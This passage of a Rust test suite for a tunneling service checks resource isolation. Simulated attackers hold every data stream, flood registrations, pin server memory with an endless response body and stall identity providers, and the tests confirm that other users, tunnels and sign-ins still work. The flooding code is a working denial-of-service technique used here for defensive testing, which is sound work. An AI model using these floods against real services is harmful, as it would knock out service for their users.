    let p = env.https_port;
    let mut held = Vec::new();
    for c in 1..=5 {
        for _ in 0..70 {
            let mut tls = env.connect(&a.hostname, p).await;
            let req = format!("GET /hold HTTP/1.1\r\nHost: {}:{p}\r\nX-Forwarded-For: 203.0.113.{c}\r\n\r\n", a.hostname);
            tls.write_all(req.as_bytes()).await.unwrap();
            held.push(tls);
        }
    }
    let until = std::time::Instant::now() + Duration::from_secs(60);
    while agent.opened(&a.id) < 224 {
        assert!(std::time::Instant::now() < until, "Eve's 350 requests opened {} streams to the agent; the app saw {}", agent.opened(&a.id), stuck.seen().len());
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    Flooded { env, _cast: cast, agent, flooded_id: a.id, stuck, sibling: b.hostname, sibling_app, _held: held }
}

/// ISO-Q2, ISO-Q1, S10, EXC-18. A tunnel's traffic can't keep control traffic from an agent: with
/// every data stream of Mallory's one connection held by Eve's requests to `flooded` (five
/// addresses, 70 requests each, an application that never answers), a ping and a registration
/// still answer at once, no address holds more than 64 streams, and the connection holds no more
/// than 224. The control: the flood did take the streams (at least 224 opened).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_agents_control_traffic_gets_through_when_its_data_streams_are_all_held() {
    let f = flooded().await;
    let mut wrong = Vec::new();
    match tokio::time::timeout(Duration::from_secs(10), f.agent.rpc(&Rpc::Ping)).await {
        Ok(magicpipes_core::proto::Response::Pong) => {}
        other => wrong.push(format!("a ping got {other:?}")),
    }
    let third = Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("third") });
    match tokio::time::timeout(Duration::from_secs(10), f.agent.rpc(&third)).await {
        Ok(magicpipes_core::proto::Response::Tunnel(_)) => {}
        other => wrong.push(format!("a registration got {other:?}")),
    }
    let seen = f.stuck.seen();
    for c in 1..=5 {
        let who = format!("203.0.113.{c}");
        let n = seen.iter().filter(|s| s.all("x-forwarded-for").iter().any(|v| v.contains(&who))).count();
        println!("{who}: {n} requests reached the application");
        if n > 64 {
            wrong.push(format!("{who} holds {n} streams"));
        }
    }
    let opened = f.agent.opened(&f.flooded_id);
    println!("streams opened for flooded: {opened}; requests the application holds: {}", seen.len());
    if seen.len() > 224 {
        wrong.push(format!("one connection holds {} data streams", seen.len()));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-Q2, S10, EXC-18. A tunnel's traffic can't take a sibling tunnel's share of the same agent:
/// with every data stream of Mallory's one connection held by Eve's requests to `flooded`, another
/// visitor's request to `sibling` is still answered. The control: it was answered before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "SEC candidate T06-1: 3.5 client addresses hold an agent connection's 224 data streams; its sibling tunnel answers 503 (EXC-18)"]
async fn a_flooded_tunnel_leaves_its_sibling_on_the_same_agent_its_share() {
    let f = flooded().await;
    let before = f.sibling_app.hits();
    let (s, body) = tokio::time::timeout(Duration::from_secs(30), get_from(&f.env, &f.sibling, "/", "198.51.100.21")).await.expect("an answer within 30 s");
    assert!(
        s == StatusCode::OK && f.sibling_app.hits() > before,
        "with the agent's data streams held by Eve's requests to another tunnel, the sibling answered {s}: {}",
        String::from_utf8_lossy(&body)
    );
}


/// LR-33, `CLAUDE.md` "Secrets" (at least 192 bits). A writable web terminal's key, as the link
/// `add` prints carries it, has at least 192 bits of randomness, and travels in the fragment, not
/// the query. The control: the link has a key.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_writable_terminals_key_has_at_least_192_bits() {
    let env = Env::new(Tls::DevCa).await;
    env.login().await;
    let rw = env.cli_json(&["add", "--shell", "--write", "--public", "--name", "rw", "--json", "--", common::os::sh()]).await;
    let _ = env.cli(&["agent", "stop"]).await;
    let url = rw["share_url"].as_str().unwrap_or_default();
    let key = url.split_once("#k=").map(|(_, k)| k).unwrap_or_default();
    assert!(!key.is_empty() && !url.contains('?'), "the control: a key in the fragment: {url}");
    let alphabet = if key.bytes().all(|b| b.is_ascii_alphanumeric()) { 62f64 } else { 64f64 };
    let bits = key.len() as f64 * alphabet.log2();
    assert!(bits >= 192.0, "the key is {} characters of {alphabet}: {bits:.1} bits", key.len());
}

// ---- T08: what one agent or one stalled peer can use up of what everyone shares (ISO-Q3, ISO-Q5) --

/// An application that answers every request with a body that never ends, written as fast as it
/// is taken, 256 KiB at a time: its port, and how many bytes it has written in all.
async fn firehose() -> (u16, std::sync::Arc<std::sync::atomic::AtomicU64>) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = l.local_addr().unwrap().port();
    let written = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(0));
    let w = written.clone();
    tokio::spawn(async move {
        while let Ok((mut c, _)) = l.accept().await {
            let w = w.clone();
            tokio::spawn(async move {
                let mut head = Vec::new();
                let mut buf = [0u8; 4096];
                while !head.windows(4).any(|x| x == b"\r\n\r\n") && head.len() < 65536 {
                    match c.read(&mut buf).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => head.extend_from_slice(&buf[..n]),
                    }
                }
                if c.write_all(b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: 1000000000000\r\n\r\n").await.is_err() {
                    return;
                }
                let chunk = vec![b'x'; 256 * 1024];
                while c.write_all(&chunk).await.is_ok() {
                    w.fetch_add(chunk.len() as u64, std::sync::atomic::Ordering::Relaxed);
                }
            });
        }
    });
    (port, written)
}

/// LR-40, EXC-22, ISO-Q3. What one agent connection can make the server hold: Mallory's machine,
/// with one connection, serves a public tunnel whose application sends without end, as fast as the
/// server's receive windows let it; Eve asks for it from four addresses, 56 requests each (224, the
/// data streams one connection gives visitors), and reads nothing. Once the application can write
/// no more, the server's resident size has grown by at most the documented 184 MiB for one agent
/// connection (ARCHITECTURE.md, EXC-22: its 128 MiB receive window, and up to 256 KiB for each of
/// the 224 streams). Prints the numbers. The
/// controls: a visitor who reads gets the body, and the flood took at least 200 streams.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_agent_connection_makes_the_server_hold_no_more_than_its_receive_window() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (port, written) = firehose().await;
    let agent = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::instance("mmmmmmmmmmmmmmmmmmmmmmmm")).await.unwrap();
    let t = info(agent.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("hose") })).await);
    agent.serve(&t.id, port);
    agent.cert_ready(&t.hostname).await;
    let p = env.https_port;
    {
        let mut tls = env.connect(&t.hostname, p).await;
        tls.write_all(format!("GET / HTTP/1.1\r\nHost: {}:{p}\r\nX-Forwarded-For: 198.51.100.30\r\n\r\n", t.hostname).as_bytes()).await.unwrap();
        let mut got = 0usize;
        let mut buf = vec![0u8; 65536];
        while got < 4 << 20 {
            let n = tokio::time::timeout(Duration::from_secs(10), tls.read(&mut buf)).await.expect("the body flows").unwrap();
            assert!(n > 0, "the control: the body flows");
            got += n;
        }
    }
    tokio::time::sleep(Duration::from_secs(1)).await;
    let pid = env.server_pid().expect("the server's pid");
    let before = resident_kib(pid);
    let at_start = written.load(std::sync::atomic::Ordering::Relaxed);

    let mut held = Vec::new();
    for c in 1..=4 {
        for _ in 0..56 {
            let mut tls = env.connect(&t.hostname, p).await;
            tls.write_all(format!("GET / HTTP/1.1\r\nHost: {}:{p}\r\nX-Forwarded-For: 203.0.113.{c}\r\n\r\n", t.hostname).as_bytes()).await.unwrap();
            held.push(tls);
        }
    }
    let until = std::time::Instant::now() + Duration::from_secs(60);
    while agent.opened(&t.id) < 200 {
        assert!(std::time::Instant::now() < until, "the control: Eve's 224 requests opened only {} streams", agent.opened(&t.id));
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    // Until the application can write no more: no progress for 3 s (at most 120 s).
    let until = std::time::Instant::now() + Duration::from_secs(120);
    let (mut last, mut still) = (0, 0);
    while still < 6 && std::time::Instant::now() < until {
        tokio::time::sleep(Duration::from_millis(500)).await;
        let now = written.load(std::sync::atomic::Ordering::Relaxed);
        still = if now == last { still + 1 } else { 0 };
        last = now;
    }
    let after = resident_kib(pid);
    let pushed = (last - at_start) >> 20;
    let grown = after.saturating_sub(before) >> 10;
    println!(
        "LR-40: server RSS {} MiB before, {} MiB after ({grown} MiB more); the application wrote {pushed} MiB to the agent's side; {} streams opened; settled: {}",
        before >> 10,
        after >> 10,
        agent.opened(&t.id),
        still >= 6
    );
    drop(held);
    tokio::time::sleep(Duration::from_secs(5)).await;
    println!("LR-40: server RSS {} MiB 5 s after the visitors closed", resident_kib(pid) >> 10);
    assert!(grown <= 184, "one agent connection made the server hold {grown} MiB more (EXC-22 names 128 MiB)");
}

/// LR-41, ISO-Q3, L29. One agent's flood of registrations and removals can't make another agent or
/// the management host wait: Mallory's machine opens four connections of one run and keeps 250
/// register-then-remove calls in flight on each for 10 s, on 40 names (under the 50 tunnels it may
/// own), connecting again whenever a connection closes, while Alice's machine pings and Alice
/// reads her tunnels through the API. Each of Alice's requests is answered within 10 s (a bound
/// that names a hang, not a speed); the times before and during are printed. The controls: they
/// are answered before, and the flood made at least 1,000 registrations. The rate on a machine's
/// registrations (`[agents] max_registrations_per_minute`, on since the audit: SEC-066) is turned
/// off here, so that the flood is what it was when this was written: with the rate on, nearly all
/// of it is refused, and how many calls find a tunnel there depends on timing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_agents_flood_of_registrations_leaves_others_their_pings_and_pages() {
    let env = Env::with_agent_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "max_registrations_per_minute = 0", "").await;
    let cast = Cast::new(&env).await;
    let alice = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aaaaaaaaaaaaaaaaaaaaaaaa")).await.unwrap();
    let sample = |what: &'static str| {
        let (env, alice, api) = (&env, &alice, cast.alice.api.clone());
        async move {
            let t = std::time::Instant::now();
            let answered = match what {
                "ping" => matches!(tokio::time::timeout(Duration::from_secs(10), alice.rpc(&Rpc::Ping)).await, Ok(magicpipes_core::proto::Response::Pong)),
                _ => matches!(tokio::time::timeout(Duration::from_secs(10), env.api("GET", "/api/v1/tunnels", Some(&api))).await, Ok((s, _)) if s == StatusCode::OK),
            };
            (answered, t.elapsed())
        }
    };
    let mut before = Vec::new();
    for _ in 0..10 {
        for what in ["ping", "page"] {
            let (ok, took) = sample(what).await;
            assert!(ok, "the control: Alice's {what} is answered before");
            before.push((what, took));
        }
    }

    let stop = tokio_util::sync::CancellationToken::new();
    let outcomes: std::sync::Arc<std::sync::Mutex<std::collections::BTreeMap<String, usize>>> = std::sync::Arc::default();
    // 250, not 256: a connection's streams are at most 256 (`mux::MAX_STREAMS`) in both directions,
    // keep-alive pings included. Even at 250 the server closes Mallory's connections every few
    // milliseconds, and refuses streams past the 64 its gateway queues (`mux::INBOUND_QUEUE`):
    // what that costs is Mallory's own.
    const IN_FLIGHT: usize = 250;
    let reconnects = std::sync::atomic::AtomicUsize::new(0);
    // One of Mallory's four connections, made again whenever it closes, with IN_FLIGHT calls in flight.
    let connection = |c: usize| {
        let (env, stop, outcomes, reconnects, token) = (&env, stop.clone(), outcomes.clone(), &reconnects, cast.laptop_m.token.clone());
        async move {
            while !stop.is_cancelled() {
                let Ok(conn) = HostileAgent::connect(env, &token, Hello::instance("mallorymallorymallorymal")).await else {
                    tokio::time::sleep(Duration::from_millis(50)).await;
                    continue;
                };
                reconnects.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                let conn = std::sync::Arc::new(conn);
                let mut workers = tokio::task::JoinSet::new();
                for i in 0..IN_FLIGHT {
                    let (conn, stop, outcomes) = (conn.clone(), stop.clone(), outcomes.clone());
                    workers.spawn(async move {
                        let note = |what: String| *outcomes.lock().unwrap().entry(what).or_default() += 1;
                        while !stop.is_cancelled() && !conn.is_closed() {
                            // 40 names, under `max_tunnels_per_agent` (50): as many registrations as can succeed.
                            let req = Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(&format!("churn-{}", (c * IN_FLIGHT + i) % 40)) });
                            match tokio::time::timeout(Duration::from_secs(30), conn.try_rpc(&req)).await {
                                Ok(Ok(magicpipes_core::proto::Response::Tunnel(t))) => {
                                    note("register: tunnel".into());
                                    match tokio::time::timeout(Duration::from_secs(30), conn.try_rpc(&Rpc::Unregister { id: t.id })).await {
                                        Ok(Ok(r)) => note(format!("unregister: {}", outcome(&r))),
                                        Ok(Err(e)) => note(format!("unregister: no answer ({:?})", e.kind())),
                                        Err(_) => note("unregister: 30 s".into()),
                                    }
                                }
                                Ok(Ok(r)) => note(format!("register: {}", outcome(&r))),
                                Ok(Err(e)) => note(format!("register: no answer ({:?})", e.kind())),
                                Err(_) => note("register: 30 s".into()),
                            }
                        }
                    });
                }
                while !stop.is_cancelled() && !conn.is_closed() {
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
                workers.abort_all();
                while workers.join_next().await.is_some() {}
            }
        }
    };
    let flood = futures_util::future::join_all((0..4).map(connection));
    let sampler = async {
        let mut during = Vec::new();
        let mut wrong = Vec::new();
        let until = std::time::Instant::now() + Duration::from_secs(10);
        while std::time::Instant::now() < until {
            for what in ["ping", "page"] {
                let (ok, took) = sample(what).await;
                if !ok {
                    wrong.push(format!("Alice's {what} wasn't answered within 10 s during the flood"));
                }
                during.push((what, took));
            }
        }
        stop.cancel();
        (during, wrong)
    };
    let (_, (during, wrong)) = tokio::join!(flood, sampler);
    let stats = |v: &[(&str, Duration)], what: &str| {
        let mut ms: Vec<u128> = v.iter().filter(|(w, _)| *w == what).map(|(_, d)| d.as_millis()).collect();
        ms.sort();
        format!("{what}: {} samples, median {} ms, max {} ms", ms.len(), ms.get(ms.len() / 2).copied().unwrap_or(0), ms.last().copied().unwrap_or(0))
    };
    println!("LR-41 before: {}; {}", stats(&before, "ping"), stats(&before, "page"));
    println!("LR-41 during: {}; {}", stats(&during, "ping"), stats(&during, "page"));
    let outcomes = outcomes.lock().unwrap().clone();
    let n: usize = outcomes.iter().filter(|(k, _)| !k.contains("no answer") && !k.contains("30 s")).map(|(_, v)| v).sum();
    println!("LR-41 flood: {n} answered calls in about 10 s on {} connections made: {outcomes:?}", reconnects.load(std::sync::atomic::Ordering::Relaxed));
    assert!(outcomes.get("register: tunnel").copied().unwrap_or(0) >= 1000, "the control: the flood made too few registrations: {outcomes:?}");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A public TCP port registration, as the real agent sends one.
fn public_port(name: &str) -> RegisterTunnel {
    RegisterTunnel { kind: magicpipes_core::proto::Kind::Tcp, visibility: Some(Visibility::Public), allow: vec!["0.0.0.0/0".into()], ..hostile::http(name) }
}

/// ISO-Q3. One machine holds at most its share of what machines share: `max_ports_per_agent`
/// public ports (3 here, of a range of 8) and `max_tunnels_per_agent` tunnels (6 here), refused
/// past that with `limit_reached`; another member's machine still gets a port and a tunnel. The
/// controls: Mallory's machine got its share, and the refusals name the limit.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_machine_holds_at_most_its_share_of_ports_and_tunnels() {
    let env = Env::with_agent_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "max_tunnels_per_agent = 6\nmax_ports_per_agent = 3", "").await;
    let cast = Cast::new(&env).await;
    let m = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let a = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let mut wrong = Vec::new();
    let mut ports = Vec::new();
    for i in 0..3 {
        ports.push(info(m.rpc(&Rpc::Register(public_port(&format!("mport-{i}")))).await).public_port.expect("the control: a port"));
    }
    let more = m.rpc(&Rpc::Register(public_port("mport-3"))).await;
    if outcome(&more) != "limit_reached" {
        wrong.push(format!("Mallory's machine's fourth port: {more:?}"));
    }
    let mut tunnels = 3;
    while tunnels < 10 {
        let r = m.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(&format!("m-{tunnels}")) })).await;
        if outcome(&r) != "tunnel" {
            if outcome(&r) != "limit_reached" {
                wrong.push(format!("the refusal of tunnel {tunnels}: {r:?}"));
            }
            break;
        }
        tunnels += 1;
    }
    if tunnels != 6 {
        wrong.push(format!("Mallory's machine holds {tunnels} tunnels, the limit is 6"));
    }
    let alices = a.rpc(&Rpc::Register(public_port("aport"))).await;
    if outcome(&alices) != "tunnel" {
        wrong.push(format!("Alice's machine got no port once Mallory's had its share: {alices:?}"));
    }
    let alices = a.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("aweb") })).await;
    if outcome(&alices) != "tunnel" {
        wrong.push(format!("Alice's machine got no tunnel once Mallory's had its share: {alices:?}"));
    }
    println!("Mallory's ports: {ports:?}; tunnels: {tunnels}");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-080, ISO-Q3, the same per member: one member with several machines (25 by default,
/// `max_agents_per_user`) holds `max_ports_per_agent` ports on each, and they are counted
/// together (`users.max_ports_per_user`: unset, a quarter of the range or a machine's share if
/// that is more, 3 here). Mallory's three machines, 3 ports each, against a range of 8: Alice's
/// machine must still get a port. The control: Alice's first port, taken before, works.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_member_cannot_take_every_public_port_with_several_machines() {
    let env = Env::with_agent_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "max_ports_per_agent = 3", "").await;
    let cast = Cast::new(&env).await;
    let a = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    assert_eq!(outcome(&a.rpc(&Rpc::Register(public_port("aport-0"))).await), "tunnel", "the control: Alice's machine gets a port");
    let mut taken = 0;
    let mut machines = vec![HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap()];
    for n in 2..=3 {
        let token = machine_token(&env, &cast.admin, &cast.mallory.id, &format!("laptop-m{n}")).await;
        machines.push(HostileAgent::connect(&env, &token, Hello::default()).await.unwrap());
    }
    for (k, m) in machines.iter().enumerate() {
        for i in 0..3 {
            if outcome(&m.rpc(&Rpc::Register(public_port(&format!("m{k}-port-{i}")))).await) == "tunnel" {
                taken += 1;
            }
        }
    }
    let alices = a.rpc(&Rpc::Register(public_port("aport-1"))).await;
    assert_eq!(outcome(&alices), "tunnel", "Mallory's {} machines took {taken} of the 8 ports and Alice's machine got: {alices:?}", machines.len());
    assert_eq!(taken, 3, "Mallory's machines hold a member's share of the ports together");
}

/// SEC-080, ISO-Q3, new certificates per member. In ACME mode every new hostname costs an order
/// from a certificate authority whose limits everyone shares. With
/// `max_new_certificates_per_user_per_day = 3`, Mallory's two machines add three new names between
/// them; the fourth is refused with `limit_reached` on either machine, and on a third machine
/// enrolled afterwards; Alice's machine still adds a name. (The ACME server here is down, as in
/// `one_machine_orders_at_most_its_share_of_new_certificates`: the order asked for is counted.)
/// The control: the first three are accepted, on two machines.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_members_machines_order_at_most_their_share_of_new_certificates() {
    let env = Env::with_settings(Tls::BrokenAcme, "trusted_proxies = [\"127.0.0.1/32\"]", "[users]\nmax_new_certificates_per_user_per_day = 3\n").await;
    let cast = Cast::new(&env).await;
    let web = |name: &str| Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(name) });
    let m1 = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let m2 = HostileAgent::connect(&env, &machine_token(&env, &cast.admin, &cast.mallory.id, "laptop-m2").await, Hello::default()).await.unwrap();
    for (m, name) in [(&m1, "new-0"), (&m1, "new-1"), (&m2, "new-2")] {
        assert_eq!(outcome(&m.rpc(&web(name)).await), "tunnel", "the control: {name}");
    }
    let m3 = HostileAgent::connect(&env, &machine_token(&env, &cast.admin, &cast.mallory.id, "laptop-m3").await, Hello::default()).await.unwrap();
    let mut wrong = Vec::new();
    for (m, what) in [(&m1, "her first machine"), (&m2, "her second"), (&m3, "a third, enrolled afterwards")] {
        let r = m.rpc(&web("new-3")).await;
        if outcome(&r) != "limit_reached" {
            wrong.push(format!("a fourth new name on {what}: {r:?}"));
        }
    }
    let a = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let alices = a.rpc(&web("alices-new")).await;
    if outcome(&alices) != "tunnel" {
        wrong.push(format!("Alice's machine got no new name once Mallory's had their share: {alices:?}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-Q3, certificates and ACME orders. In ACME mode every new hostname costs an order from a
/// certificate authority whose limits all agents share, so a machine may add at most
/// `max_new_certificates_per_day` new names (3 here): the fourth is refused with `limit_reached`,
/// removing one gives nothing back, and another member's machine still adds a name. The ACME
/// server here is down (`Tls::BrokenAcme`): what is counted is the order asked for, not its result.
/// The control: the first three are accepted.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_machine_orders_at_most_its_share_of_new_certificates() {
    let env = Env::with_agent_settings(Tls::BrokenAcme, "trusted_proxies = [\"127.0.0.1/32\"]", "max_new_certificates_per_day = 3", "").await;
    let cast = Cast::new(&env).await;
    let m = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let a = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let web = |name: &str| Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(name) });
    let mut first = Vec::new();
    for i in 0..3 {
        first.push(info(m.rpc(&web(&format!("new-{i}"))).await));
    }
    let mut wrong = Vec::new();
    let fourth = m.rpc(&web("new-3")).await;
    if outcome(&fourth) != "limit_reached" {
        wrong.push(format!("the fourth new name: {fourth:?}"));
    }
    assert_eq!(outcome(&m.rpc(&Rpc::Unregister { id: first[0].id.clone() }).await), "ok");
    let after = m.rpc(&web("new-4")).await;
    if outcome(&after) != "limit_reached" {
        wrong.push(format!("a new name after removing one: {after:?}"));
    }
    let alices = a.rpc(&web("alices-new")).await;
    if outcome(&alices) != "tunnel" {
        wrong.push(format!("Alice's machine couldn't add a name: {alices:?}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// What a stalled identity provider does to everyone else: provider `idp`'s token endpoint never
/// answers (`FakeOidc::hold_token` with no permits) while 32 sign-ins through it wait on it (as many
/// as an outage gathers, or as Eve starts: an attempt and a callback with any code need no
/// account). Meanwhile, each within 10 s (a bound that names a hang, not a speed): Carol's password
/// sign-in, a visitor's request to Alice's public `site`, and Bob's sign-in through another
/// provider, `idp2`, which answers. The controls: all three work before, and `idp`'s sign-ins
/// reached its token endpoint.
struct Stalled {
    before: (bool, Duration, bool, Duration, bool, Duration),
    during: (bool, Duration, bool, Duration, bool, Duration),
    at_the_provider: usize,
}

async fn a_stalled_provider() -> Stalled {
    use std::sync::atomic::Ordering::SeqCst;
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (idp, idp2) = (common::FakeOidc::start().await, common::FakeOidc::start().await);
    let app = CountingApp::start("alice-site").await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    add_provider(&env, &cast.root.cookie, &idp, "idp", &["link_by_email"]).await;
    add_provider(&env, &cast.root.cookie, &idp2, "idp2", &["link_by_email"]).await;
    *idp.person.lock().unwrap() = common::OidcPerson::new("mallory-sub", &cast.mallory.email);
    *idp2.person.lock().unwrap() = common::OidcPerson::new("bob-sub", &cast.bob.email);
    assert!(oidc_sign_in(&env, "idp").await.cookie.is_some(), "the control: idp signs people in");
    let timed = || async {
        let t = std::time::Instant::now();
        let password = tokio::time::timeout(Duration::from_secs(10), env.ui("/login", None, Some(&[("email", cast.carol.email.as_str()), ("password", PASSWORD)])))
            .await
            .is_ok_and(|r| r.cookie.is_some());
        let password_took = t.elapsed();
        let t = std::time::Instant::now();
        let reached = tokio::time::timeout(Duration::from_secs(10), env.get_public(&site, "/")).await.is_ok_and(|r| r.0 == StatusCode::OK);
        let reached_took = t.elapsed();
        let t = std::time::Instant::now();
        let other = tokio::time::timeout(Duration::from_secs(10), oidc_sign_in(&env, "idp2")).await.is_ok_and(|r| r.cookie.is_some());
        (password, password_took, reached, reached_took, other, t.elapsed())
    };
    let before = timed().await;
    assert!(before.0 && before.2 && before.4, "the control: everything works before: {before:?}");

    let hold = std::sync::Arc::new(tokio::sync::Semaphore::new(0));
    let mut stalled = common::OidcPerson::new("mallory-sub", &cast.mallory.email);
    stalled.hold_token = Some(hold.clone());
    *idp.person.lock().unwrap() = stalled;
    let mut pending = Vec::new();
    for _ in 0..32 {
        let start = env.ui("/auth/oidc/idp", None, None).await;
        let attempt = start.cookie.clone().expect("attempt cookie");
        let (_, back) = plain_get(start.location.as_deref().unwrap()).await;
        let callback = back.strip_prefix(&format!("https://{}:{}", env.mgmt_host, env.mgmt_port)).expect("back to the management host").to_string();
        pending.push((callback, attempt));
    }
    let callbacks = futures_util::future::join_all(pending.iter().map(|(callback, attempt)| env.ui(callback, Some(attempt), None)));
    let probe = async {
        // At least one waits at the token endpoint, then the rest have had their moment.
        let until = std::time::Instant::now() + Duration::from_secs(10);
        while idp.token_requests.load(SeqCst) < 1000 {
            assert!(std::time::Instant::now() < until, "the control: no sign-in reached idp's token endpoint");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        tokio::time::sleep(Duration::from_millis(500)).await;
        let at_the_provider = idp.token_requests.load(SeqCst) / 1000;
        let during = timed().await;
        hold.add_permits(64);
        (during, at_the_provider)
    };
    let (_, (during, at_the_provider)) = tokio::join!(callbacks, probe);
    println!("stalled provider: {at_the_provider} sign-ins waiting at it; before {before:?}; during {during:?} (password, took, site, took, idp2, took)");
    Stalled { before, during, at_the_provider }
}

/// ISO-Q5. An identity provider that never answers holds up neither password sign-ins nor tunnel
/// traffic (see [`a_stalled_provider`]).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_provider_that_never_answers_holds_up_no_password_sign_in_or_tunnel() {
    let s = a_stalled_provider().await;
    assert!(s.before.0 && s.before.2, "the control");
    assert!(s.during.0, "Carol's password sign-in wasn't answered within 10 s while {} sign-ins waited at a provider", s.at_the_provider);
    assert!(s.during.2, "the site wasn't answered within 10 s while {} sign-ins waited at a provider", s.at_the_provider);
}

/// ISO-Q5. An identity provider that never answers holds up only its own sign-ins, not another
/// provider's (see [`a_stalled_provider`]).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_provider_that_never_answers_holds_up_no_other_providers_sign_in() {
    let s = a_stalled_provider().await;
    assert!(s.before.4, "the control: idp2 signs Bob in before");
    assert!(s.during.4, "Bob's sign-in through idp2 failed while {} sign-ins waited at idp", s.at_the_provider);
}

/// SEC-073, ASVS 12.2.1: mail set to cross the network in clear (`tls = "none"` to a host that
/// isn't this machine) is named on the Settings page, in the Email section, with what it means.
/// The control: the same section for mail to this machine says nothing of it. With
/// `MP_SAVE_PAGE=<dir>`, both pages are saved there (`mail-in-clear.html`, `mail-local.html`) for
/// a look in a browser.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_settings_page_says_when_mail_crosses_the_network_in_clear() {
    let mut pages = Vec::new();
    for (name, host) in [("mail-in-clear", "mail.example.test"), ("mail-local", "127.0.0.1")] {
        let smtp = format!("[smtp]\nhost = \"{host}\"\nport = 25\ntls = \"none\"\nfrom = \"MagicPipes <magicpipes@example.test>\"\n");
        let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", &smtp).await;
        let cast = Cast::new(&env).await;
        let page = env.ui("/settings", Some(&cast.root.cookie), None).await;
        assert_eq!(page.status, StatusCode::OK, "the control: the Settings page opens: {}", page.html);
        if let Ok(dir) = std::env::var("MP_SAVE_PAGE") {
            std::fs::write(std::path::Path::new(&dir).join(format!("{name}.html")), &page.html).unwrap();
        }
        let email = page.html.split_once(r#"id="email""#).map(|(_, rest)| visible_text(rest)).unwrap_or_default();
        pages.push((host, email));
    }
    let (elsewhere, here) = (&pages[0].1, &pages[1].1);
    assert!(here.contains("no encryption") && !here.contains("Not encrypted"), "the control: mail to this machine gets no warning: {here}");
    assert!(elsewhere.contains("Not encrypted") && elsewhere.contains("can be read on their way"), "mail in clear to another host isn't named: {elsewhere}");
}

/// The words of a page's body, without its markup.
fn visible_text(html: &str) -> String {
    let body = html.split_once("<body").map_or(html, |(_, b)| b);
    let (mut text, mut in_tag) = (String::new(), false);
    for c in body.chars() {
        match c {
            '<' => in_tag = true,
            '>' => {
                in_tag = false;
                text.push(' ');
            }
            c if !in_tag => text.push(c),
            _ => {}
        }
    }
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// SEC-081's rest, ISO-Q5 (the owner's decision 9: a share that shrinks as providers are added).
/// Two identity providers, `idp` and `idp3`, never answer their token endpoints while 16 sign-ins
/// through each are sent to them (with three providers each may hold 5 of the server's 16
/// exchanges). Bob's sign-in through `idp2`, which answers, must still work within 10 s. Prints
/// what Bob got and how long it took, and once the providers are let go, whether `idp2` works
/// again. The controls: `idp2` signs Bob in before, and both stalled providers have sign-ins
/// waiting at their token endpoints, each its whole share.
///
/// As first written (T08) the control waited for 8 sign-ins at each stalled provider, the share
/// of that time, which two providers can't both hold once the third keeps its own; it now waits
/// for 5 at each. What the test asserts about Bob is unchanged.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_providers_that_never_answer_hold_up_no_third_providers_sign_in() {
    use std::sync::atomic::Ordering::SeqCst;
    let env = server().await;
    let cast = Cast::new(&env).await;
